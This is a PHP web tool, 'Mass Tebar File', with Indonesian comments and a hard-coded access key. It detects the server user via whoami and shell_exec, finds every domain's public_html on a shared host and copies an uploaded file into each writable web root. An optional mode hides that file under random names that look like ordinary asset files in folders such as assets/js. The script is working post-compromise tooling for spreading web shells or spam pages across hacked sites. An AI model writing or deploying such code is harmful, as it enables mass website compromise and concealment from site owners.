<?php
error_reporting(E_ALL);
ini_set('display_errors', 1);

// ====== PROTEKSI ======
$PASSWORD = 'tbl';
if (!isset($_GET['key']) || $_GET['key'] !== $PASSWORD) {
    die('Forbidden');
}

// ====== HELPER ======
function h($s) { return htmlspecialchars($s, ENT_QUOTES, 'UTF-8'); }
function rname($len = 8) {
    $c = 'abcdefghijklmnopqrstuvwxyz0123456789';
    $s = '';
    for ($i = 0; $i < $len; $i++) $s .= $c[mt_rand(0, strlen($c) - 1)];
    return $s;
}

// ============================================================
// 1. AUTO DETECT USER
// ============================================================
$detectedUser = null;
$userMethod   = '';

// Cara 1: posix_getpwuid
if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
    $u = @posix_getpwuid(posix_geteuid());
    if ($u && !empty($u['name'])) {
        $detectedUser = $u['name'];
        $userMethod = 'posix_getpwuid';
    }
}

// Cara 2: exec whoami
if (!$detectedUser && function_exists('exec')) {
    $out = @exec('whoami 2>/dev/null', $arr, $ret);
    if ($ret === 0 && !empty(trim($out))) {
        $detectedUser = trim($out);
        $userMethod = 'exec whoami';
    }
}

// Cara 3: shell_exec whoami
if (!$detectedUser && function_exists('shell_exec')) {
    $out = @shell_exec('whoami 2>/dev/null');
    if (!empty(trim($out))) {
        $detectedUser = trim($out);
        $userMethod = 'shell_exec whoami';
    }
}

// Cara 4: get_current_user (fallback — ambil dari owner script)
if (!$detectedUser) {
    $detectedUser = @get_current_user();
    $userMethod = 'get_current_user (fallback)';
}

// Cara 5: getenv USER
if (!$detectedUser) {
    $env = @getenv('USER');
    if ($env) { $detectedUser = $env; $userMethod = 'getenv USER'; }
}

// ============================================================
// 2. AUTO DETECT BASE DIR (coba banyak pola)
// ============================================================
$kandidat = array();

if ($detectedUser) {
    // Pola-pola yang Anda sebutkan
    $kandidat[] = '/home/' . $detectedUser . '/domains';
    $kandidat[] = '/home/' . $detectedUser . '/domain';
    $kandidat[] = '/home/' . $detectedUser . '/public_html/domains';
    $kandidat[] = '/home/' . $detectedUser . '/public_html';
    $kandidat[] = '/home/' . $detectedUser . '/www';
    $kandidat[] = '/home/' . $detectedUser;
    $kandidat[] = '/var/www/' . $detectedUser . '/domains';
    $kandidat[] = '/ /var/www/365pharm/' . $detectedUser;
}

// Pola berdasarkan lokasi script
$kandidat[] = dirname(__FILE__);
$kandidat[] = dirname(dirname(__FILE__)) . '/domains';
$kandidat[] = dirname(dirname(dirname(__FILE__))) . '/domains';
$kandidat[] = dirname(dirname(dirname(dirname(__FILE__)))) . '/domains';

// Fallback: scan /home/*/domains
$BASE_DIR   = null;
$baseMethod = '';
$dicoba     = array();

foreach ($kandidat as $k) {
    if (!$k) continue;
    $k = rtrim($k, '/');
    if (in_array($k, $dicoba)) continue;
    $dicoba[] = $k;

    if (is_dir($k)) {
        // Cek apakah folder ini punya subfolder domain dengan public_html
        $punya = false;
        $items = @scandir($k);
        if ($items) {
            foreach ($items as $d) {
                if ($d == '.' || $d == '..') continue;
                if (is_dir($k . '/' . $d . '/public_html')) { $punya = true; break; }
            }
        }
        if ($punya) {
            $BASE_DIR   = $k;
            $baseMethod = 'kandidat: ' . $k;
            break;
        }
    }
}

// Fallback terakhir: scan /home/*/domains
if (!$BASE_DIR && is_dir('/home')) {
    $homes = @scandir('/home');
    if ($homes) {
        foreach ($homes as $u) {
            if ($u == '.' || $u == '..') continue;
            $try = '/home/' . $u . '/domains';
            if (is_dir($try)) {
                $items = @scandir($try);
                $punya = false;
                if ($items) foreach ($items as $d) {
                    if ($d == '.' || $d == '..') continue;
                    if (is_dir($try . '/' . $d . '/public_html')) { $punya = true; break; }
                }
                if ($punya) {
                    $BASE_DIR   = $try;
                    $baseMethod = 'fallback scan /home/*/domains';
                    $detectedUser = $u;
                    $userMethod = 'dari folder /home/*';
                    break;
                }
            }
        }
    }
}

// ============================================================
// 3. OPSI: FIND OTOMATIS (kalau enabled)
// ============================================================
$findResults = array();
$findEnabled = isset($_GET['find']) && $_GET['find'] == '1';

if ($findEnabled && function_exists('shell_exec')) {
    // Cari semua public_html dalam radius 4 level dari /home/user
    $scanRoot = $detectedUser ? '/home/' . $detectedUser : '/home';
    $cmd = 'find ' . escapeshellarg($scanRoot) . ' -maxdepth 5 -type d -name public_html 2>/dev/null';
    $out = @shell_exec($cmd);
    if ($out) {
        foreach (explode("\n", trim($out)) as $line) {
            $line = trim($line);
            if ($line && is_dir($line)) $findResults[] = $line;
        }
    }
}

// ============================================================
// 4. SCAN DOMAIN (dari BASE_DIR)
// ============================================================
$domains = array();
if ($BASE_DIR && is_dir($BASE_DIR)) {
    $items = @scandir($BASE_DIR);
    if ($items) foreach ($items as $d) {
        if ($d == '.' || $d == '..') continue;
        $path = $BASE_DIR . '/' . $d . '/public_html';
        if (is_dir($path)) {
            $domains[] = array(
                'domain' => $d,
                'path'   => $path,
                'write'  => is_writable($path),
                'url'    => 'https://' . $d,
            );
        }
    }
}

// ============================================================
// 5. INFO
// ============================================================
$info = array();
$info[] = array('ok', 'PHP ' . PHP_VERSION . ' — script: ' . __FILE__);
$info[] = array($detectedUser ? 'ok' : 'err',
    'User terdeteksi: ' . ($detectedUser ? $detectedUser : 'TIDAK DIKETAHUI') . ' (via ' . $userMethod . ')');
$info[] = array($BASE_DIR ? 'ok' : 'err',
    'Base dir: ' . ($BASE_DIR ? $BASE_DIR : 'TIDAK DITEMUKAN') . ($baseMethod ? ' (' . $baseMethod . ')' : ''));
$info[] = array('ok', 'Total domain ditemukan: ' . count($domains));

// ============================================================
// 6. UPLOAD DIR
// ============================================================
$UPLOAD_DIR = dirname(__FILE__) . '/_tebar_uploads';
if (!is_dir($UPLOAD_DIR)) @mkdir($UPLOAD_DIR, 0755, true);
$info[] = array(is_writable($UPLOAD_DIR) ? 'ok' : 'err',
    'Upload dir: ' . $UPLOAD_DIR . (is_writable($UPLOAD_DIR) ? ' ✓' : ' ✗'));

// ============================================================
// 7. HANDLE POST
// ============================================================
$pesan = array();
$action = isset($_POST['action']) ? $_POST['action'] : '';

if ($action === 'upload') {
    if (!isset($_FILES['file']) || $_FILES['file']['error'] !== UPLOAD_ERR_OK) {
        $pesan[] = array('err', 'Upload gagal (kode: ' . (isset($_FILES['file']['error']) ? $_FILES['file']['error'] : '?') . ')');
    } else {
        $f = $_FILES['file'];
        $namaAman = preg_replace('/[^a-zA-Z0-9._-]/', '_', $f['name']);
        $dest = $UPLOAD_DIR . '/' . $namaAman;
        if (move_uploaded_file($f['tmp_name'], $dest)) {
            @chmod($dest, 0644);
            @file_put_contents($UPLOAD_DIR . '/.active', $namaAman);
            $pesan[] = array('ok', 'Upload berhasil: ' . $namaAman . ' (' . number_format($f['size']) . ' bytes)');
        } else {
            $pesan[] = array('err', 'Gagal simpan file');
        }
    }
}

if ($action === 'hapus') {
    $aktif = @trim(@file_get_contents($UPLOAD_DIR . '/.active'));
    if ($aktif && file_exists($UPLOAD_DIR . '/' . $aktif)) {
        @unlink($UPLOAD_DIR . '/' . $aktif);
        @unlink($UPLOAD_DIR . '/.active');
        $pesan[] = array('ok', 'File dihapus: ' . $aktif);
    }
}

if ($action === 'pilih' && !empty($_POST['pilih'])) {
    $pilih = basename($_POST['pilih']);
    if (file_exists($UPLOAD_DIR . '/' . $pilih)) {
        @file_put_contents($UPLOAD_DIR . '/.active', $pilih);
        $pesan[] = array('ok', 'File aktif: ' . $pilih);
    }
}

// ============================================================
// 8. FILE AKTIF
// ============================================================
$fileAktif = @trim(@file_get_contents($UPLOAD_DIR . '/.active'));
$fileAktif = $fileAktif ? $fileAktif : null;
$SUMBER    = $fileAktif ? $UPLOAD_DIR . '/' . $fileAktif : null;

// ============================================================
// 9. PROSES TEBAR
// ============================================================
$hasil = array();
$metode = isset($_POST['metode']) ? $_POST['metode'] : 'asli';

if ($action === 'tebar') {
    if (!$SUMBER || !file_exists($SUMBER)) {
        $pesan[] = array('err', 'File sumber tidak ada. Upload dulu!');
    } else {
        $isiAsli = file_get_contents($SUMBER);
        $extAsli = strtolower(pathinfo($fileAktif, PATHINFO_EXTENSION));

        $prefixPool = array('app','main','core','init','loader','runtime','vendor','index','common','util','config','setup','boot','bundle','chunk','module','helper','worker','service');
        $folderPool = array('assets','assets/js','assets/css','assets/img','js','css','img','images','media','files','static','static/js','static/css','inc','lib','core','tmp','cache');
        $extPool    = array('js','css','json','txt','xml','html');

        $namaBersama = null;

        foreach ($domains as $d) {
            $log = array('domain' => $d['domain'], 'status' => '', 'pesan' => '', 'file' => '', 'url' => '', 'path' => '');

            if (!$d['write']) {
                $log['status'] = 'fail'; $log['pesan'] = 'tidak writable';
                $hasil[] = $log; continue;
            }

            if ($metode === 'samar_sama') {
                if ($namaBersama === null) {
                    $namaBersama = $prefixPool[array_rand($prefixPool)] . '.' . rname(6) . '.' . rname(4) . '.' . ($extAsli ? $extAsli : $extPool[array_rand($extPool)]);
                }
                $namaRelatif = $namaBersama;
                $target = $d['path'] . '/' . $namaBersama;
            } elseif ($metode === 'samar_beda') {
                $folder = $folderPool[array_rand($folderPool)];
                $nama = $prefixPool[array_rand($prefixPool)] . '.' . rname(6) . '.' . rname(4) . '.' . ($extAsli ? $extAsli : $extPool[array_rand($extPool)]);
                $dir = $d['path'] . '/' . $folder;
                if (!is_dir($dir)) @mkdir($dir, 0755, true);
                $target = $dir . '/' . $nama;
                $namaRelatif = $folder . '/' . $nama;
            } else {
                $namaRelatif = $fileAktif;
                $target = $d['path'] . '/' . $fileAktif;
            }

            $ok = @file_put_contents($target, $isiAsli);
            if ($ok !== false) {
                @chmod($target, 0644);
                $log['status'] = 'ok'; $log['pesan'] = 'berhasil';
            } else {
                $log['status'] = 'fail'; $log['pesan'] = 'gagal tulis';
            }
            $log['file'] = $namaRelatif;
            $log['path'] = $target;
            $log['url']  = $d['url'] . '/' . $namaRelatif;
            $hasil[] = $log;
        }
    }
}

// ============================================================
// 10. DAFTAR FILE UPLOAD
// ============================================================
$uploadedFiles = array();
if (is_dir($UPLOAD_DIR)) {
    $items = @scandir($UPLOAD_DIR);
    if ($items) foreach ($items as $f) {
        if ($f == '.' || $f == '..' || $f == '.active') continue;
        $p = $UPLOAD_DIR . '/' . $f;
        if (is_file($p)) $uploadedFiles[] = array('name' => $f, 'size' => filesize($p), 'time' => filemtime($p));
    }
}

$totalOk = 0; $totalFail = 0;
foreach ($hasil as $h) {
    if ($h['status'] === 'ok') $totalOk++; else $totalFail++;
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Mass Tebar File — Auto Detect</title>
<style>
body { font-family: Arial, sans-serif; background: #f3f4f6; margin: 0; padding: 20px; color: #111; }
.box { max-width: 1100px; margin: 0 auto; background: #fff; padding: 25px; border-radius: 8px; box-shadow: 0 2px 8px rgba(0,0,0,0.1); }
h1 { margin-top: 0; }
h2 { color: #333; border-bottom: 2px solid #e5e7eb; padding-bottom: 8px; margin-top: 25px; }
.info-item { padding: 8px 12px; margin: 5px 0; border-radius: 4px; font-size: 13px; font-family: monospace; word-break: break-all; }
.info-ok  { background: #d1fae5; color: #065f46; }
.info-err { background: #fee2e2; color: #991b1b; }
.pesan { padding: 10px 14px; margin: 8px 0; border-radius: 6px; font-size: 14px; }
.pesan-ok  { background: #d1fae5; color: #065f46; border-left: 4px solid #059669; }
.pesan-err { background: #fee2e2; color: #991b1b; border-left: 4px solid #dc2626; }
table { width: 100%; border-collapse: collapse; margin-top: 10px; font-size: 13px; }
th, td { padding: 8px 10px; text-align: left; border-bottom: 1px solid #e5e7eb; vertical-align: top; }
th { background: #f9fafb; font-weight: 600; }
tr.ok td { background: #f0fdf4; }
tr.fail td { background: #fef2f2; }
.badge { display: inline-block; padding: 3px 10px; border-radius: 4px; font-size: 11px; font-weight: bold; }
.badge-ok { background: #059669; color: #fff; }
.badge-fail { background: #dc2626; color: #fff; }
.url-link { display: inline-block; color: #2563eb; text-decoration: none; font-family: monospace; font-size: 12px; background: #eff6ff; padding: 4px 8px; border-radius: 4px; border: 1px solid #bfdbfe; word-break: break-all; max-width: 100%; }
.url-link:hover { background: #dbeafe; text-decoration: underline; }
.url-link::before { content: "🔗 "; }
.path-text { font-family: monospace; font-size: 11px; color: #6b7280; word-break: break-all; display: block; margin-top: 4px; }
button { background: #2563eb; color: #fff; border: none; padding: 10px 20px; font-size: 14px; border-radius: 6px; cursor: pointer; font-weight: bold; }
button:hover { background: #1d4ed8; }
button.danger { background: #dc2626; padding: 12px 24px; font-size: 15px; }
button.danger:hover { background: #b91c1c; }
button.ghost { background: #6b7280; padding: 5px 12px; font-size: 12px; }
button.ghost:hover { background: #4b5563; }
button.warn { background: #f59e0b; }
button.warn:hover { background: #d97706; }
.stat { display: inline-block; padding: 10px 20px; margin: 5px 5px 5px 0; border-radius: 6px; font-weight: bold; }
.stat-ok { background: #d1fae5; color: #065f46; }
.stat-fail { background: #fee2e2; color: #991b1b; }
.stat-total { background: #e0e7ff; color: #3730a3; }
.upload-zone { border: 2px dashed #2563eb; border-radius: 8px; padding: 30px; text-align: center; background: #eff6ff; cursor: pointer; transition: 0.2s; display: block; }
.upload-zone:hover { background: #dbeafe; }
.upload-zone input { display: none; }
.upload-zone .icon { font-size: 40px; }
.upload-zone .text { color: #1d4ed8; font-weight: bold; font-size: 15px; margin-top: 8px; }
.file-item { display: flex; justify-content: space-between; align-items: center; padding: 10px 14px; background: #f9fafb; border-radius: 6px; margin: 6px 0; border: 1px solid #e5e7eb; font-size: 13px; }
.file-item.aktif { border-color: #059669; background: #d1fae5; }
.mode-box { display: flex; gap: 10px; flex-wrap: wrap; margin-bottom: 15px; }
.mode-item { flex: 1; min-width: 200px; background: #f9fafb; border: 2px solid #e5e7eb; border-radius: 8px; padding: 12px; cursor: pointer; }
.mode-item.selected { border-color: #2563eb; background: #eff6ff; }
.mode-item input { margin-right: 6px; }
.mode-item .title { font-weight: bold; font-size: 14px; margin-bottom: 4px; }
.mode-item .desc { font-size: 12px; color: #6b7280; }
code { background: #f3f4f6; padding: 2px 6px; border-radius: 3px; font-size: 12px; }
.footer { text-align: center; color: #9ca3af; font-size: 12px; margin-top: 20px; }
.copy-btn { background: #f3f4f6; color: #374151; border: 1px solid #d1d5db; padding: 4px 8px; font-size: 11px; border-radius: 4px; cursor: pointer; margin-left: 5px; }
.copy-btn:hover { background: #e5e7eb; }
.url-cell { max-width: 400px; }
.path-candidate { background: #f9fafb; border: 1px solid #e5e7eb; border-radius: 6px; padding: 8px 12px; margin: 4px 0; font-family: monospace; font-size: 12px; display: flex; justify-content: space-between; align-items: center; }
.path-candidate.found { border-color: #059669; background: #d1fae5; }
.path-candidate .status { font-weight: bold; }
</style>
</head>
<body>
<div class="box">

    <h1>🚀 Mass Tebar File — Auto Detect</h1>

    <h2>📋 Info Sistem</h2>
    <?php foreach ($info as $i): ?>
        <div class="info-item info-<?= $i[0] ?>">
            <?= $i[0] === 'ok' ? '✓' : '✗' ?> <?= h($i[1]) ?>
        </div>
    <?php endforeach; ?>

    <!-- KANDIDAT PATH -->
    <h2>🔍 Path yang Dicoba (<?= count($dicoba) ?>)</h2>
    <?php foreach ($dicoba as $k): ?>
        <?php $found = ($k === $BASE_DIR); ?>
        <div class="path-candidate <?= $found ? 'found' : '' ?>">
            <span><?= h($k) ?></span>
            <span class="status">
                <?php if ($found): ?>
                    <span style="color:#059669;">✓ DIPAKAI</span>
                <?php elseif (is_dir($k)): ?>
                    <span style="color:#f59e0b;">folder ada (tidak dipakai)</span>
                <?php else: ?>
                    <span style="color:#9ca3af;">tidak ada</span>
                <?php endif; ?>
            </span>
        </div>
    <?php endforeach; ?>

    <?php if ($findEnabled): ?>
    <h2>🔎 Hasil Find Otomatis (<?= count($findResults) ?>)</h2>
    <?php if (empty($findResults)): ?>
        <p style="color:#991b1b;">Tidak ada public_html ditemukan via find.</p>
    <?php else: ?>
        <?php foreach ($findResults as $fr): ?>
            <div class="path-candidate"><?= h($fr) ?></div>
        <?php endforeach; ?>
    <?php endif; ?>
    <?php endif; ?>

    <?php foreach ($pesan as $p): ?>
        <div class="pesan pesan-<?= $p[0] ?>"><?= $p[0] === 'ok' ? '✓' : '✗' ?> <?= h($p[1]) ?></div>
    <?php endforeach; ?>

    <!-- UPLOAD -->
    <h2>📤 Upload File Sumber</h2>
    <form method="post" enctype="multipart/form-data">
        <input type="hidden" name="action" value="upload">
        <label class="upload-zone" for="fileInput">
            <div class="icon">📁</div>
            <div class="text" id="uploadText">Klik untuk pilih file</div>
            <input type="file" name="file" id="fileInput" required>
        </label>
        <div style="margin-top:10px;"><button type="submit">⬆️ Upload</button></div>
    </form>
    <script>
        document.getElementById('fileInput').addEventListener('change', function() {
            if (this.files.length) {
                document.getElementById('uploadText').innerHTML = '📄 ' + this.files[0].name + ' (' + (this.files[0].size/1024).toFixed(1) + ' KB)';
            }
        });
    </script>

    <?php if (count($uploadedFiles) > 0): ?>
    <div style="margin-top:15px;">
        <strong>File di server (<?= count($uploadedFiles) ?>):</strong>
        <?php foreach ($uploadedFiles as $f): ?>
        <div class="file-item <?= $fileAktif === $f['name'] ? 'aktif' : '' ?>">
            <div>
                <?= $fileAktif === $f['name'] ? '✅' : '📄' ?>
                <strong><?= h($f['name']) ?></strong>
                <span style="color:#666;"> — <?= number_format($f['size']) ?> bytes — <?= date('Y-m-d H:i', $f['time']) ?></span>
            </div>
            <div>
                <?php if ($fileAktif !== $f['name']): ?>
                <form method="post" style="display:inline;">
                    <input type="hidden" name="action" value="pilih">
                    <input type="hidden" name="pilih" value="<?= h($f['name']) ?>">
                    <button type="submit" class="ghost">Pilih</button>
                </form>
                <?php else: ?>
                <span class="badge badge-ok">AKTIF</span>
                <?php endif; ?>
            </div>
        </div>
        <?php endforeach; ?>
        <?php if ($fileAktif): ?>
        <form method="post" style="margin-top:10px;" onsubmit="return confirm('Hapus file aktif?')">
            <input type="hidden" name="action" value="hapus">
            <button type="submit" class="ghost">🗑️ Hapus File Aktif</button>
        </form>
        <?php endif; ?>
    </div>
    <?php endif; ?>

    <!-- DAFTAR DOMAIN -->
    <h2>📁 Daftar Domain (<?= count($domains) ?>)</h2>
    <?php if (count($domains) === 0): ?>
        <p style="color:#991b1b;">
            Tidak ada domain ditemukan. Base dir: <code><?= h($BASE_DIR ? $BASE_DIR : '(kosong)') ?></code><br>
            Coba akses dengan <code>?find=1</code> untuk cari otomatis via <code>find</code>.
        </p>
    <?php else: ?>
    <table>
        <thead><tr><th>#</th><th>Domain</th><th>Writable</th><th>Path</th><th>URL</th></tr></thead>
        <tbody>
            <?php $i = 1; foreach ($domains as $d): ?>
            <tr>
                <td><?= $i++ ?></td>
                <td><strong><?= h($d['domain']) ?></strong></td>
                <td><?= $d['write'] ? '<span class="badge badge-ok">✓</span>' : '<span class="badge badge-fail">✗</span>' ?></td>
                <td><code style="font-size:11px;"><?= h($d['path']) ?></code></td>
                <td class="url-cell">
                    <a href="<?= h($d['url']) ?>" target="_blank" class="url-link"><?= h($d['url']) ?></a>
                </td>
            </tr>
            <?php endforeach; ?>
        </tbody>
    </table>
    <?php endif; ?>

    <!-- HASIL -->
    <?php if (count($hasil) > 0): ?>
    <h2>✅ Hasil Tebar — URL Lengkap</h2>
    <div>
        <span class="stat stat-ok">✓ Sukses: <?= $totalOk ?></span>
        <span class="stat stat-fail">✗ Gagal: <?= $totalFail ?></span>
        <span class="stat stat-total">📊 Total: <?= count($hasil) ?></span>
    </div>

    <table>
        <thead>
            <tr><th style="width:30px;">#</th><th style="width:60px;">Status</th><th style="width:180px;">Domain</th><th>URL Hasil</th></tr>
        </thead>
        <tbody>
            <?php $i = 1; foreach ($hasil as $h): ?>
            <tr class="<?= $h['status'] ?>">
                <td><?= $i++ ?></td>
                <td>
                    <?php if ($h['status'] === 'ok'): ?>
                        <span class="badge badge-ok">✓ OK</span>
                    <?php else: ?>
                        <span class="badge badge-fail">✗ FAIL</span>
                    <?php endif; ?>
                </td>
                <td><strong><?= h($h['domain']) ?></strong></td>
                <td>
                    <?php if ($h['status'] === 'ok' && $h['url']): ?>
                        <a href="<?= h($h['url']) ?>" target="_blank" class="url-link"><?= h($h['url']) ?></a>
                        <button type="button" class="copy-btn" onclick="copyUrl('<?= h($h['url']) ?>', this)">📋 Copy</button>
                        <span class="path-text">📁 <?= h($h['path']) ?></span>
                    <?php else: ?>
                        <span style="color:#991b1b;"><?= h($h['pesan']) ?></span>
                    <?php endif; ?>
                </td>
            </tr>
            <?php endforeach; ?>
        </tbody>
    </table>

    <div style="margin-top:15px;">
        <button type="button" onclick="copyAll(this)">📋 Copy Semua URL</button>
    </div>

    <div id="allUrls" style="display:none;"><?php
        $urls = array();
        foreach ($hasil as $h) if ($h['status'] === 'ok') $urls[] = $h['url'];
        echo h(implode("\n", $urls));
    ?></div>
    <?php endif; ?>

    <!-- EKSEKUSI -->
    <h2>⚡ Eksekusi</h2>
    <?php if ($SUMBER && file_exists($SUMBER) && count($domains) > 0): ?>
    <form method="post" onsubmit="return confirm('Yakin tebar ke <?= count($domains) ?> domain?')">
        <input type="hidden" name="action" value="tebar">

        <div class="mode-box">
            <label class="mode-item selected" onclick="pilihMode(this)">
                <input type="radio" name="metode" value="asli" checked>
                <div class="title">📄 Nama Asli</div>
                <div class="desc">domain.com/<?= h($fileAktif) ?></div>
            </label>
            <label class="mode-item" onclick="pilihMode(this)">
                <input type="radio" name="metode" value="samar_sama">
                <div class="title">🔒 Samar Sama</div>
                <div class="desc">domain.com/app.a7x3k2.json</div>
            </label>
            <label class="mode-item" onclick="pilihMode(this)">
                <input type="radio" name="metode" value="samar_beda">
                <div class="title">🎲 Samar Beda</div>
                <div class="desc">domain.com/assets/js/core.k2m9.json</div>
            </label>
        </div>

        <div style="background:#eff6ff; padding:12px; border-radius:6px; margin-bottom:15px; font-size:13px;">
            File aktif: <strong><?= h($fileAktif) ?></strong> (<?= number_format(filesize($SUMBER)) ?> bytes)
        </div>

        <button type="submit" class="danger">🚀 TEBAR SEKARANG</button>
    </form>
    <?php else: ?>
    <p style="color:#991b1b;">Belum bisa tebar. Upload file dulu & pastikan ada domain.</p>
    <?php endif; ?>

    <div class="footer">
        Mass Tebar File &mdash; <?= date('Y-m-d H:i:s') ?>
        &mdash; <a href="?key=<?= h($PASSWORD) ?>&find=1" style="color:#2563eb;">🔎 Cari otomatis dengan find</a>
    </div>
</div>

<script>
function pilihMode(el) {
    var items = document.querySelectorAll('.mode-item');
    for (var i = 0; i < items.length; i++) items[i].classList.remove('selected');
    el.classList.add('selected');
    el.querySelector('input').checked = true;
}
function copyUrl(url, btn) {
    if (navigator.clipboard) {
        navigator.clipboard.writeText(url).then(function() {
            btn.textContent = '✓ Copied';
            setTimeout(function() { btn.textContent = '📋 Copy'; }, 1500);
        });
    }
}
function copyAll(btn) {
    var urls = document.getElementById('allUrls').textContent;
    if (navigator.clipboard) {
        navigator.clipboard.writeText(urls).then(function() {
            btn.textContent = '✓ Semua URL tercopy (' + urls.split('\n').length + ')';
            setTimeout(function() { btn.textContent = '📋 Copy Semua URL'; }, 2000);
        });
    }
}
</script>
</body>
</html>